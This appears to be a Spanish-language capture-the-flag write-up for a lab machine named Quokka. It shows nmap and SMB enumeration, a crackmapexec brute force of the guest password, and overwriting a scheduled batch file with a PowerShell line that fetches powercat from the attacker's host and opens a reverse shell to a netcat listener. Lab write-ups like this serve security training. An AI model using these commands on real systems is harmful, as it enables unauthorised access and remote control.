
<img width="759" alt="image" src="https://github.com/user-attachments/assets/a629450e-f669-41d8-b593-0e653229417c">


Primero realizaremos un nmap, **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn IP** , donde descubriremos los puertos **80,135,139,445**

<img width="191" alt="image" src="https://github.com/user-attachments/assets/d2688fb7-701a-48c1-8919-9b0465a6ae9b">

Tras analizar los puertos, vamos a listar los recursos compartidos del puerto SMB para ello ejecutaremos el siguiente comando
**smbclient -L IP -N**

<img width="376" alt="image" src="https://github.com/user-attachments/assets/2ff6325d-4dc7-4b78-b586-1f130f40c698">


Como observamos tenemos varios recursos compartidos, así que antes de acceder analizamos el nmap y vemos que se accedió con el usuario **guest**

<img width="469" alt="usuarioguest" src="https://github.com/user-attachments/assets/535ffb73-7444-47be-a5d5-9216592d07ce">


Vamos a averiguar la contraseña de dicho usuario, y comprobaremos donde tenemos permisos, para esta tarea primero usaremos el comando.
**crackmapexec smb IP -u 'usuario' -p /usr/share/wordlists/rockyou.txt**

<img width="463" alt="image" src="https://github.com/user-attachments/assets/61733242-496a-4cef-9bf1-f992d01c481d">

Donde descubrimos que el usuario **guest** tiene como contraseña **123456**. Ahora vamos a ver qué permisos tenemos sobre estos recursos, para ello ejecutamos el siguiente comando **smbmap -H ipVictima  -u guest -p 123456** ,como observamos solo tenemos permiso en la carpeta **Compartido**

<img width="436" alt="image" src="https://github.com/user-attachments/assets/91f0ea11-da09-47e4-acd1-b4eb8e2f6aa3">


Así que, accederemos al recurso compartido y revisaremos todos sus archivos para acceder usaremos el comando: **smbclient -U guest%123456 //Ip/Compartido**.
Tras revisar todo el contenido, lo que nos interesa está en el recurso **\Compartido\Proyecto\Quokka\Código**

<img width="325" alt="image" src="https://github.com/user-attachments/assets/3ceef05b-c11e-4cdf-b66d-8ed3b3756331">

Donde descargaremos el archivo **mantenimiento.bat** y leeremos su contenido

<img width="327" alt="image" src="https://github.com/user-attachments/assets/b7353d08-98fe-4587-968e-e447832f271f">

<img width="469" alt="image" src="https://github.com/user-attachments/assets/b3b806a5-4f4e-4cd4-9529-c2335aad13d8">

Donde descubrimos que este ejecutable por lote, se ejecuta **cada minuto** esto significa que si lo modificamos podremos tener una **reverse-shell**
para ello haremos lo siguiente, modificaremos el archivo **mantenimiento.bat** con la siguiente linea de comandos.
**powershell -c "IEX(New-Object System.Net.WebClient).DownloadString('http://IP KALI/powercat.ps1');powercat -c IP KALI -p 4444 -e cmd"**

Este script lo que hará que la máquina Quokka acceda a nuestro equipo y descargue un archivo llamado powercat.ps1 y acto seguido cree una reverse shell.

PD: lo que yo he hecho es comentar tanto el código que viene, como el exit para ello he puesto delante una #

<img width="464" alt="image" src="https://github.com/user-attachments/assets/8df72e98-3e18-4196-a472-8d1c13c343cd">

El contenido de powercat.ps1 lo he sacado de github (https://github.com/besimorhino/powercat/tree/master) 

Una vez tenemos el **powercat.ps1**, y modificado el contenido del archivo **mantenimiento.bat**, levantaremos un servidor web en kali, para ello ejecutamos **python -m http.server80** y en otra shell, la pondremos en escucha con **nc -lvnp 4444** 

<img width="850" alt="image" src="https://github.com/user-attachments/assets/cce3863d-81b6-4f9f-9f97-bac79826f1ca">

y en la shell donde estamos conectados por SMB subiremos el archivo **mantenimiento.bat** modificado, usando **put mantenimiento.bat**

<img width="455" alt="image" src="https://github.com/user-attachments/assets/775ff131-9abd-4787-bfb5-ea1479d3654f">

Una vez subido, esperamos 1 minuto y ya tendremos acceso a la máquina QuoKKA.

Ahora solo nos falta buscar las flag. La flag de usuario la podemos encontrar en **C:\Users\0mar\Desktop\user.txt**

<img width="266" alt="image" src="https://github.com/user-attachments/assets/bd60cea7-0e5c-432f-b913-4a2fa22767b5">

<img width="257" alt="image" src="https://github.com/user-attachments/assets/70feb335-63f6-4e2d-98ff-d03ff5eab9d3">


y la Flag de administrador la tenemos en **C:\Users\administrador\admin.txt**

<img width="284" alt="image" src="https://github.com/user-attachments/assets/5d8fdf36-66b4-4a14-b8c8-602cad1420c8">






